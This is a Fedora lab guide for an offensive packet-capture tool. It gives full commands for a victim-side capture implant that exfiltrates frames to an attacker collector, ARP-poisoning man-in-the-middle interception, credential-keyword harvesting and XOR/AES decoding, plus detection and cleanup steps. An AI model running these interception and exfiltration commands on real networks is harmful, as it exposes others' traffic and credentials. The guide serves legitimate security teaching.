# Fedora VM Lab Guide

This guide explains how to build, run, observe, analyze, and clean up the project on **Fedora**, using only VMs and networks you own.

The examples use three VMs on an isolated `192.168.56.0/24` network:

| VM | Lab IP | Purpose |
|---|---:|---|
| Attacker | `192.168.56.10` | Runs the collector; optionally runs ARP poisoning and capture |
| Victim | `192.168.56.20` | Generates traffic; optionally runs the capture implant |
| Server | `192.168.56.30` | Runs a small HTTP server that the victim visits |

Use different addresses if your lab uses another subnet. Replace interface names, connection names, usernames, and paths with your own.

> **Scope:** ARP poisoning changes how other machines route packets, and traffic capture can expose private data. Use this only on your own isolated lab VMs or where you have explicit authorization. Do not run it on workplace, school, public, hosting-provider, or shared networks.

---

## 1. What the project actually does

This is a real packet-capture and interception tool, not a traffic simulator.

It has four commands:

| Command | Where it runs | What it does |
|---|---|---|
| `sniff` | Victim or attacker | Captures raw frames with libpcap, optionally writes a local pcap, and/or sends frames to a collector |
| `collect` | Attacker | Receives frames, writes one pcap per connection, and prints HTTP/DNS/TLS/credential-like hits |
| `arp` | Attacker | Sends forged ARP replies so two lab hosts send each other's traffic through the attacker |
| `ifaces` | Any machine | Lists capture interfaces and addresses |

Two helper programs are included:

| Program | Purpose |
|---|---|
| `selftest` | Sends one synthetic frame to the collector; verifies the protocol without root |
| `crackxor` | Practices decryption of single-byte XOR, repeating-key XOR, and AES with a known key |

There is no persistence, privilege escalation, stealth, antivirus evasion, or automatic exploitation. You start and stop every component yourself.

### The two lab exercises

1. **Capture and exfiltration:** run `sniff` on the victim. Every matching frame is sent to the attacker.
2. **ARP man-in-the-middle:** run `arp` and `sniff` on the attacker. The victim and server continue communicating, but their packets pass through the attacker first.

For passive HTTPS observation, HTTP application-cookie replay, and trusted-CA TLS interception, continue with [docs/SESSION_HIJACKING_LAB.md](docs/SESSION_HIJACKING_LAB.md).

---

## 2. Repository layout

```text
snaffle/
├── cmd/
│   ├── snaffle/main.go      # sniff, collect, arp, and ifaces commands
│   ├── crackxor/main.go     # Offline decryption practice CLI
│   └── selftest/main.go     # Collector protocol self-test
├── internal/                # Capture, protocol, inspection, collector, and helpers
├── docs/                    # Architecture, protocol, testing, and limitations
├── go.mod                   # Go module and dependency versions
├── go.sum                   # Dependency checksums
├── README.md
└── LAB_GUIDE.md             # This guide
```

---

## 3. Install build and analysis tools on Fedora

Run this on each VM where you will compile the project:

```bash
sudo dnf update -y
sudo dnf install -y golang git libpcap libpcap-devel tcpdump wireshark-cli python3
```

Package purposes:

- `golang`: compiles the programs.
- `libpcap-devel`: headers and library needed at build time.
- `libpcap`: runtime capture library needed when running the binary.
- `tcpdump`: quick packet and ARP inspection.
- `wireshark-cli`: provides `tshark` for pcap analysis.
- `python3`: runs the lab HTTP server and creates decryption test data.

Check the installation:

```bash
go version
pkg-config --modversion libpcap
tshark --version | head -n 1
```

Clone and build:

```bash
git clone https://github.com/AnouarMohamed/snaffle.git
cd snaffle
go mod download
go build -o snaffle ./cmd/snaffle
go build -o crackxor ./cmd/crackxor
go build -o selftest ./cmd/selftest
```

The build produces three files in the current directory:

```text
snaffle    main capture/interception program
crackxor   decryption practice program
selftest   collector test client
```

If you copy `snaffle` to another Fedora VM instead of building there, install at least the runtime dependency on that VM:

```bash
sudo dnf install -y libpcap
```

Building separately on each VM is usually simpler and avoids library-version mismatches.

---

## 4. Test the collector without root

This test does **not** capture real traffic. It verifies that the collector, framing protocol, pcap writer, and quick-hit output work before you configure the VMs.

### Terminal 1 — start the collector

```bash
cd ~/snaffle
mkdir -p loot/selftest
./snaffle collect -l 127.0.0.1:4444 -o loot/selftest
```

Expected output:

```text
[+] collector listening on 127.0.0.1:4444 (plain TCP), PCAPs -> loot/selftest/
```

`127.0.0.1` means only programs on the same machine can connect.

### Terminal 2 — send the test frame

```bash
cd ~/snaffle
./selftest -a 127.0.0.1:4444
```

Expected client output:

```text
[+] HELLO + one HTTP FRAME accepted by 127.0.0.1:4444
```

Expected collector output will resemble:

```text
[+] capture 127.0.0.1:... up: host=selftest iface=synthetic0 linktype=1 -> loot/selftest/selftest-....pcap
[credential] 10.0.0.10:44444 -> 10.0.0.20:80 | heuristic: credential-like keyword "login": POST /login HTTP/1.1
[HTTP] 10.0.0.10:44444 -> 10.0.0.20:80 | heuristic: credential-like data: Body: user=admin&password=hunter2
[+] capture 127.0.0.1:... closed cleanly
```

Read the generated pcap:

```bash
cd ~/snaffle
PCAP=$(find loot/selftest -type f -name '*.pcap' -print -quit)
tcpdump -nn -A -r "$PCAP" 'tcp port 80'
```

You should see the synthetic HTTP request and `password=hunter2` near the end of the packet output.

Stop the collector with **Ctrl-C** in Terminal 1.

---

## 5. Prepare the three-VM isolated network

### 5.1 Virtual machine network settings

A convenient VirtualBox arrangement is:

- **Adapter 1:** NAT, used for package installation and cloning the repository.
- **Adapter 2:** Host-only Adapter, attached to the **same host-only network** on all three VMs.
- On Adapter 2, set **Promiscuous Mode → Allow VMs** or **Allow All** while learning. This lets virtual adapters observe frames not originally addressed to them.

Keep the lab traffic on Adapter 2. Do not bridge the lab adapter to a physical network.

The equivalent libvirt/virt-manager setup is an isolated virtual network shared by all three VMs.

### 5.2 Find the host-only interface and NetworkManager connection

On each VM:

```bash
ip -br link
ip -br -4 address
nmcli -f NAME,DEVICE,TYPE connection show
```

Identify the interface connected to the host-only network. Fedora commonly names it `enp0s8`, `ens3`, or similar. Do not assume it is `eth0`.

Set two shell variables on each VM, replacing the example values:

```bash
IFACE=enp0s8
CON="Wired connection 2"
```

`CON` must exactly match the NetworkManager connection name shown by `nmcli`.
Shell variables are local to each terminal. Set `IFACE` again in every new terminal that uses it, especially the capture and ARP terminals; an empty `-i` lets `sniff` choose another interface.

### 5.3 Assign static lab addresses

The NAT adapter can keep DHCP and its default route. These commands change only the host-only connection.

**Attacker:**

```bash
sudo nmcli connection modify "$CON" \
  ipv4.method manual \
  ipv4.addresses 192.168.56.10/24 \
  ipv4.gateway "" \
  ipv4.dns ""
sudo nmcli connection up "$CON"
```

**Victim:**

```bash
sudo nmcli connection modify "$CON" \
  ipv4.method manual \
  ipv4.addresses 192.168.56.20/24 \
  ipv4.gateway "" \
  ipv4.dns ""
sudo nmcli connection up "$CON"
```

**Server:**

```bash
sudo nmcli connection modify "$CON" \
  ipv4.method manual \
  ipv4.addresses 192.168.56.30/24 \
  ipv4.gateway "" \
  ipv4.dns ""
sudo nmcli connection up "$CON"
```

Check the results on each VM:

```bash
ip -br -4 address show dev "$IFACE"
ip route
```

### 5.4 Test connectivity before interception

From the attacker:

```bash
ping -c 2 192.168.56.20
ping -c 2 192.168.56.30
```

From the victim:

```bash
ping -c 2 192.168.56.10
ping -c 2 192.168.56.30
```

Do not continue until these pings work.

---

## 6. Lab 1 — real capture on the victim and exfiltration to the attacker

This exercise does not use ARP poisoning. The victim captures its own packets and sends copies to the attacker.

### Step 1 — start the HTTP server on the server VM

```bash
sudo firewall-cmd --permanent --add-port=8080/tcp
sudo firewall-cmd --reload
python3 -m http.server 8080 --bind 192.168.56.30
```

Leave this terminal running. Python will print each HTTP request it receives.

### Step 2 — start the collector on the attacker VM

Allow the lab port through Fedora's firewall:

```bash
sudo firewall-cmd --permanent --add-port=4444/tcp
sudo firewall-cmd --reload
```

Start the collector:

```bash
cd ~/snaffle
mkdir -p loot/lab1
./snaffle collect -l 0.0.0.0:4444 -o loot/lab1
```

`0.0.0.0` listens on every local address. Use `192.168.56.10:4444` instead if you want to restrict it to the lab interface:

```bash
./snaffle collect -l 192.168.56.10:4444 -o loot/lab1
```

### Step 3 — start capture on the victim VM

```bash
cd ~/snaffle
sudo ./snaffle sniff \
  -i "$IFACE" \
  -a 192.168.56.10:4444 \
  -f 'host 192.168.56.30 and tcp port 8080' \
  -w /tmp/victim-local.pcap
```

What each option means:

- `-i`: interface to capture on.
- `-a`: attacker collector address. Omit this if you only want a local pcap.
- `-f`: Berkeley Packet Filter. This example captures only victim/server HTTP traffic.
- `-w`: also save a local pcap on the victim.
- `-k`: optional XOR obfuscation key; leave it out for plaintext exfiltration.
- `-s`: snapshot length, default `65535` bytes.

The program prints the final filter. It automatically appends an exclusion for the collector address so it does not capture its own exfiltration and create a feedback loop:

```text
(host 192.168.56.30 and tcp port 8080) and (not host 192.168.56.10)
```

### Step 4 — generate traffic on the victim VM

Open a second terminal on the victim:

```bash
curl -v 'http://192.168.56.30:8080/?username=student&password=lab-only'
```

This sends a normal HTTP GET request. The password is intentionally fake lab data.

### Step 5 — observe the attacker

The collector should print lines resembling:

```text
[http] 192.168.56.20:... -> 192.168.56.30:8080 | GET /?username=student&password=lab-only HTTP/1.1
[hit "password"] 192.168.56.20:... -> 192.168.56.30:8080 | GET /?username=student&password=lab-only HTTP/1.1
```

It also writes a pcap named after the victim hostname and connection address.

Select the newest capture and inspect HTTP requests:

```bash
cd ~/snaffle
PCAP=$(find loot/lab1 -type f -name '*.pcap' -printf '%T@ %p\n' | sort -nr | head -n 1 | cut -d' ' -f2-)
printf 'Capture: %s\n' "$PCAP"
tshark -r "$PCAP" \
  -Y 'http.request' \
  -T fields \
  -e frame.time \
  -e ip.src \
  -e ip.dst \
  -e http.request.method \
  -e http.host \
  -e http.request.uri
```

### Step 6 — stop Lab 1

1. Press **Ctrl-C** in the victim's `sniff` terminal.
2. Press **Ctrl-C** in the attacker's collector terminal.
3. Leave the server running if you will continue to Lab 2.

---

## 7. Lab 2 — real ARP man-in-the-middle interception

In this exercise, no capture program runs on the victim. The attacker poisons the victim and server ARP caches, forwards their packets, captures them, and stores them in a local collector.

All machines remain on `192.168.56.0/24`.

> The `-g` option means “IP address to impersonate.” It is normally a gateway, but in this lab it is the server (`192.168.56.30`). ARP poisoning works only within the same layer-2 broadcast domain; it does not cross a router.

### Step 1 — start a local collector on the attacker

```bash
cd ~/snaffle
mkdir -p loot/lab2
./snaffle collect -l 127.0.0.1:4444 -o loot/lab2
```

Because this collector listens only on loopback, no additional firewall opening is needed.

### Step 2 — capture on the attacker

Open a second attacker terminal:

```bash
cd ~/snaffle
sudo ./snaffle sniff \
  -i "$IFACE" \
  -a 127.0.0.1:4444 \
  -f 'host 192.168.56.20 and host 192.168.56.30' \
  -w /tmp/mitm-local.pcap
```

The capture sees packets only after poisoning begins in the next step.

### Step 3 — enable forwarding and start ARP poisoning

Open a third attacker terminal:

```bash
cd ~/snaffle
sysctl -n net.ipv4.ip_forward | sudo tee /tmp/lab-old-ip-forward
sudo sysctl -w net.ipv4.ip_forward=1
sudo ./snaffle arp \
  -i "$IFACE" \
  -t 192.168.56.20 \
  -g 192.168.56.30 \
  -p 2s
```

The program:

1. Resolves the real victim and server MAC addresses with ARP requests.
2. Tells the victim: “`192.168.56.30` is at the attacker's MAC address.”
3. Tells the server: “`192.168.56.20` is at the attacker's MAC address.”
4. Repeats those replies every two seconds so the forged entries remain in place.
5. Restores the original mappings when you press **Ctrl-C**.

Expected output resembles:

```text
[+] victim 192.168.56.20 @ ... | gw 192.168.56.30 @ ... | me 192.168.56.10 @ ...
[!] enable forwarding now: sysctl -w net.ipv4.ip_forward=1
[+] poisoning 192.168.56.20 <-> 192.168.56.30 ; Ctrl-C to restore
```

IP forwarding is essential. Without it, packets addressed to the victim or server arrive at the attacker and stop there, so the victim's connection hangs instead of passing through the lab MITM.

### Step 4 — prove that the ARP entries changed

On the attacker, find your MAC address:

```bash
cat "/sys/class/net/$IFACE/address"
```

On the victim:

```bash
ip neigh show 192.168.56.30
```

While poisoning is active, the MAC shown for `192.168.56.30` should be the **attacker's** MAC, not the server's real MAC.

On the server:

```bash
ip neigh show 192.168.56.20
```

The MAC for `192.168.56.20` should likewise be the attacker's MAC.

You can also watch the forged replies from a VM on the same lab network:

```bash
sudo tcpdump -nn -e -i "$IFACE" arp
```

### Step 5 — generate victim traffic

On the victim:

```bash
curl -v 'http://192.168.56.30:8080/?username=student&password=mitm-lab'
```

The request should still succeed because the attacker forwards it. The Python server should print the request. At the same time, the attacker's collector should print HTTP and password hits and write a pcap.

This demonstrates the difference between:

- **Capture only:** traffic is copied from one host.
- **MITM:** traffic is redirected through another host, which must forward it to preserve connectivity.

### Step 6 — analyze the MITM capture

On the attacker:

```bash
cd ~/snaffle
PCAP=$(find loot/lab2 -type f -name '*.pcap' -printf '%T@ %p\n' | sort -nr | head -n 1 | cut -d' ' -f2-)
tshark -r "$PCAP" -q -z conv,tcp
tshark -r "$PCAP" \
  -Y 'http.request' \
  -T fields \
  -e ip.src \
  -e ip.dst \
  -e http.request.method \
  -e http.request.uri
```

### Step 7 — stop and restore the lab

On the attacker:

1. Press **Ctrl-C** in the ARP terminal and wait for the restoration-attempt message. Verify both hosts' neighbor tables afterward; transmitted restoration replies are not independent verification.
2. Restore the previous forwarding value:

   ```bash
   sudo sysctl -w "net.ipv4.ip_forward=$(cat /tmp/lab-old-ip-forward)"
   ```

3. Press **Ctrl-C** in the capture terminal.
4. Press **Ctrl-C** in the collector terminal.

From the victim, test normal communication again:

```bash
ping -c 2 192.168.56.30
curl 'http://192.168.56.30:8080/'
ip neigh show 192.168.56.30
```

If the ARP process was killed with `kill -9`, it could not send restoration packets. Flush the affected neighbor entry and let normal ARP relearn it:

```bash
# On the victim
sudo ip neigh flush to 192.168.56.30 dev "$IFACE"
ping -c 2 192.168.56.30

# On the server
sudo ip neigh flush to 192.168.56.20 dev "$IFACE"
ping -c 2 192.168.56.20
```

---

## 8. Understand the capture and exfiltration protocol

`sniff` and `collect` use version 1 of a length-prefixed protocol. Every message has this binary layout:

```text
Offset  Size  Meaning
0       4     Big-endian total message length, including these 6 framing bytes
4       2     Big-endian JSON header length
6       N     Strictly validated JSON message header
6+N     ...   Raw captured frame bytes for FRAME; empty for control messages
```

The first message is `HELLO`, followed by sequence-numbered `FRAME` and `HEARTBEAT` messages. `ERROR` reports protocol failures and `CLOSE` ends a session. The JSON includes capture interface and link type in the hello, and Unix-nanosecond timestamps plus original wire lengths in frames.

The collector writes received frame bytes into a standard PCAP with nanosecond timestamps. It does not convert frames into a text log, so Wireshark, `tshark`, and `tcpdump` can analyze them normally. See [docs/protocol.md](docs/protocol.md) for exact fields, limits, sequencing, and error behavior.

### Plaintext, TLS, and `-k` mode

Without TLS or `-k`, frame payloads cross the connection unchanged. For authenticated transport, configure the collector with a certificate and the sniffer with its trusted CA:

```bash
# Attacker
./snaffle collect -l 192.168.56.10:4444 -o loot/tls \
  -tls-cert server-cert.pem -tls-key server-key.pem

# Victim
sudo ./snaffle sniff -i "$IFACE" -a 192.168.56.10:4444 \
  -tls-ca lab-ca.pem -tls-server-name collector.lab
```

Add `-tls-client-ca lab-ca.pem` on the collector and `-tls-cert`/`-tls-key` on the sniffer for mutual TLS. `-tls-insecure` disables server verification and is only for disposable lab certificates.

With matching `-k` keys and no TLS, only the raw frame payload is XOR-obfuscated. Repeating XOR has no authentication or meaningful confidentiality, headers remain plaintext, and a wrong key corrupts the PCAP. It exists for encoding exercises, not secure transport. Do not treat it as a substitute for TLS.

### What the quick-hit output does and does not do

The collector performs bounded TCP sequence-aware reassembly and prints:

- HTTP request lines, including requests split across ordinary TCP segments.
- DNS names over UDP and reassembled TCP DNS.
- TLS ClientHello SNI and session IDs, plus echoed ServerHello session IDs, from reassembled unencrypted handshakes. Session IDs are identifiers, not decryption keys.
- Heuristic lines containing strings such as `password`, `login`, `token`, or `flag{`.

It is not a full endpoint TCP-stack emulator and does not decrypt application protocols. Flow count, memory, buffering, and expiration are bounded. See [docs/limitations.md](docs/limitations.md) before interpreting missing or heuristic results.

---

## 9. Analyze a pcap

Set `PCAP` to the file you want to inspect, then use these commands.

### Conversations and endpoints

```bash
tshark -r "$PCAP" -q -z conv,tcp
tshark -r "$PCAP" -q -z endpoints,ip
```

These show who communicated, which ports were used, and how much data each direction carried.

### HTTP requests

```bash
tshark -r "$PCAP" \
  -Y 'http.request' \
  -T fields \
  -e ip.src \
  -e ip.dst \
  -e http.request.method \
  -e http.host \
  -e http.request.uri
```

### DNS names

```bash
tshark -r "$PCAP" \
  -Y 'dns.flags.response == 0' \
  -T fields \
  -e ip.src \
  -e dns.qry.name
```

### TLS server names without decrypting TLS

```bash
tshark -r "$PCAP" \
  -Y 'tls.handshake.type == 1' \
  -T fields \
  -e ip.src \
  -e ip.dst \
  -e tls.handshake.extensions_server_name
```

SNI usually reveals the requested hostname, but not URLs, request bodies, or response contents.

### Follow a stream in the terminal

First identify a stream number:

```bash
tshark -r "$PCAP" -q -z conv,tcp
```

Then replace `0` with the desired stream index:

```bash
tshark -r "$PCAP" -q -z follow,tcp,ascii,0
```

### Export one direction of a TCP stream as raw bytes

This is useful before trying an offline decoder. Replace the stream number and source IP:

```bash
tshark -r "$PCAP" \
  -Y 'tcp.stream eq 0 && ip.src == 192.168.56.20 && tcp.len > 0' \
  -T fields -e tcp.payload |
  tr -d '\n' |
  xxd -r -p > /tmp/stream.bin
```

This simple extraction is suitable for short, clean lab streams. Retransmissions, packet loss, and overlapping segments require proper stream reassembly in Wireshark.

---

## 10. Decrypt or decode captured data

There is no universal “decrypt pcap” operation. First identify the protocol and encryption, then obtain the required session keys or application key.

### 10.1 Plain HTTP, DNS, FTP, and similar protocols

These need no decryption. Follow the relevant stream or export its bytes. TLS is different: packet capture alone does not reveal application plaintext.

### 10.2 TLS with a key log from your own client

Browsers and some other TLS clients can write per-session secrets when `SSLKEYLOGFILE` is set. This is the normal way to debug your own TLS traffic.

On the client VM, before starting the client:

```bash
install -m 600 /dev/null /tmp/tls-keys.log
SSLKEYLOGFILE=/tmp/tls-keys.log firefox https://example.com
```

Capture the entire connection, including its handshake. Then decode with `tshark`:

```bash
tshark \
  -o tls.keylog_file:/tmp/tls-keys.log \
  -r "$PCAP" \
  -Y 'http or http2'
```

In Wireshark GUI, set:

```text
Edit → Preferences → Protocols → TLS
→ (Pre)-Master-Secret log filename
```

to `/tmp/tls-keys.log`.

Important limitations:

- The key log must belong to the captured TLS sessions.
- Old sessions cannot be decrypted from a key log created later.
- A server's RSA private key alone normally does **not** decrypt modern TLS 1.3 or ECDHE sessions.
- Go programs do not automatically honor `SSLKEYLOGFILE` unless the application explicitly supports it.

### 10.3 Single-byte XOR practice

Create a known sample:

```bash
cd ~/snaffle
printf 'flag{lab_only} username=student password=lab-only\n' > /tmp/plain.bin
python3 - <<'PY'
from pathlib import Path
p = Path('/tmp/plain.bin').read_bytes()
Path('/tmp/single-xor.bin').write_bytes(bytes(b ^ 0x42 for b in p))
PY
```

Try every possible one-byte key:

```bash
./crackxor -m single -in /tmp/single-xor.bin
```

The program scores each result using printable characters and common text. It prints the best five candidates to stderr and writes the highest-scoring plaintext to stdout. For this sample, the key should be `0x42`.

Save the best result instead of printing it:

```bash
./crackxor -m single -in /tmp/single-xor.bin -out /tmp/single-decoded.bin
cat /tmp/single-decoded.bin
```

### 10.4 Repeating-key XOR with known plaintext

Create a sample using the five-byte key `lab12`:

```bash
python3 - <<'PY'
from pathlib import Path
p = Path('/tmp/plain.bin').read_bytes()
key = b'lab12'
Path('/tmp/repeat-xor.bin').write_bytes(
    bytes(b ^ key[i % len(key)] for i, b in enumerate(p))
)
PY
```

Because the plaintext starts with `flag{` and the key is five bytes long, those five known bytes recover the entire key:

```bash
./crackxor \
  -m repeat \
  -in /tmp/repeat-xor.bin \
  -known 'flag{' \
  -klen 5 \
  -out /tmp/repeat-decoded.bin
cat /tmp/repeat-decoded.bin
```

If `-klen` exceeds the number of known plaintext bytes, the tool falls back to a simple frequency heuristic that assumes the most common byte in each key column decodes to a space. That heuristic needs enough suitable text and is not guaranteed to succeed.

### 10.5 AES when the key is already known

Create a 128-bit key, IV, and sample ciphertext with OpenSSL:

```bash
KEY=000102030405060708090a0b0c0d0e0f
IV=101112131415161718191a1b1c1d1e1f

openssl enc -aes-128-ecb \
  -K "$KEY" -nosalt \
  -in /tmp/plain.bin -out /tmp/aes-ecb.bin

openssl enc -aes-128-cbc \
  -K "$KEY" -iv "$IV" -nosalt \
  -in /tmp/plain.bin -out /tmp/aes-cbc.bin
```

Decrypt ECB:

```bash
./crackxor -m aes -in /tmp/aes-ecb.bin -key "$KEY"
```

Decrypt CBC:

```bash
./crackxor -m aes -in /tmp/aes-cbc.bin -key "$KEY" -iv "$IV"
```

The helper strips valid PKCS#7 padding. ECB uses no IV. CBC requires the correct IV for the first block. These examples demonstrate offline decoding with known parameters; they do not discover AES keys.

---

## 11. How a defender can detect this lab activity

The activity is intentionally easy to observe.

### ARP poisoning indicators

- Repeated unsolicited ARP replies every two seconds.
- An IP address suddenly maps to a different MAC address.
- The victim and server both associate each other's IP with the attacker's MAC.

Watch ARP traffic:

```bash
sudo tcpdump -nn -e -i "$IFACE" arp
```

Check neighbor mappings:

```bash
ip neigh show
```

### Exfiltration indicators

- A long-lived outbound TCP connection to port `4444`.
- Sustained upload from the victim to the collector.
- JSON strings such as `"iface"`, `"linktype"`, `"ts"`, and `"olen"` in the stream.

Watch the connection on the victim:

```bash
ss -tpn | grep ':4444'
sudo tcpdump -nn -A -i "$IFACE" 'tcp port 4444'
```

Using `-k` does not hide those JSON headers or the existence, endpoints, timing, and size of the connection.

### Host indicators

- `sniff` and `arp` normally require root or packet-capture capabilities.
- `arp` requires `net.ipv4.ip_forward=1` for transparent forwarding.
- The programs print their actions to the terminal and create pcap files.
- No component installs a service or restarts itself after a reboot.

---

## 12. Troubleshooting

### `pcap open ... Operation not permitted`

Packet capture needs privileges. Use `sudo`, or assign capabilities deliberately:

```bash
sudo setcap cap_net_raw,cap_net_admin=eip ./snaffle
getcap ./snaffle
```

To return to normal execution without file capabilities:

```bash
sudo setcap -r ./snaffle
```

Rebuilding or copying the binary may change its capabilities, so check with `getcap` if behavior changes.

### `libpcap.so... cannot open shared object file`

Install the runtime library on the machine running the binary:

```bash
sudo dnf install -y libpcap
```

### Build errors mentioning `pcap.h`

Install development headers:

```bash
sudo dnf install -y libpcap-devel
```

### `no ARP reply ... within 4s`

Check all of the following:

- Victim and server IP addresses are correct.
- They are powered on and reachable with `ping` before poisoning.
- All three host-only adapters are on the same virtual network and subnet.
- `-i` names the host-only interface, not the NAT interface.
- No VM has a second conflicting address on the same subnet.

### Victim connects before poisoning but hangs afterward

Enable forwarding on the attacker:

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

Stop poisoning before changing anything else, restore the original forwarding value after the lab, and retest.

### No packets appear in the collector

- Confirm the victim is actually generating traffic.
- Check the BPF filter printed at capture startup.
- Check that the collector address and port are reachable:

  ```bash
  # Run on the victim
  curl -v telnet://192.168.56.10:4444
  ```

  A successful TCP connection followed by a protocol error is enough to confirm reachability. Stop that test with Ctrl-C if it remains connected.
- Confirm Fedora Firewall allows the port on the attacker.
- In VirtualBox, set the host-only adapter's promiscuous mode to **Allow VMs** or **Allow All**.

### Pcap exists but has no decoded HTTP

The pcap header is written when an implant connects, even before frames arrive. Generate traffic after both programs are running. Also verify the protocol is actually HTTP rather than HTTPS; TLS application data will not decode as HTTP without session keys.

### The lab network stays broken after killing the ARP program

Flush the affected neighbor entries as shown in the Lab 2 cleanup section. Use **Ctrl-C**, not `kill -9`, so the program can restore the original MAC mappings.

---

## 13. Remove the lab firewall openings

When all exercises are finished:

```bash
# Attacker
sudo firewall-cmd --permanent --remove-port=4444/tcp
sudo firewall-cmd --reload

# Server
sudo firewall-cmd --permanent --remove-port=8080/tcp
sudo firewall-cmd --reload
```

Confirm that forwarding is back to its original value on the attacker:

```bash
sysctl net.ipv4.ip_forward
```

Delete captures separately if you no longer need them:

```bash
rm -rf ~/snaffle/loot
rm -f /tmp/victim-local.pcap /tmp/mitm-local.pcap /tmp/stream.bin
```

---

## 14. Compact command reference

```bash
# List interfaces
./snaffle ifaces

# Collector
./snaffle collect -l 192.168.56.10:4444 -o loot

# Capture and exfiltrate
sudo ./snaffle sniff -i enp0s8 -a 192.168.56.10:4444 -f 'tcp or udp'

# Capture locally only
sudo ./snaffle sniff -i enp0s8 -f 'tcp port 8080' -w capture.pcap

# Capture locally and exfiltrate at the same time
sudo ./snaffle sniff -i enp0s8 -a 192.168.56.10:4444 -w capture.pcap

# ARP MITM between a victim and gateway/server
sudo ./snaffle arp -i enp0s8 -t 192.168.56.20 -g 192.168.56.30 -p 2s

# Collector protocol test
./selftest -a 127.0.0.1:4444

# XOR/AES practice
./crackxor -m single -in input.bin
./crackxor -m repeat -in input.bin -known 'flag{' -klen 5
./crackxor -m aes -in input.bin -key HEX_KEY [-iv HEX_IV]
```

For the complete, safe sequence, use Labs 1 and 2 above rather than copying individual commands out of context.
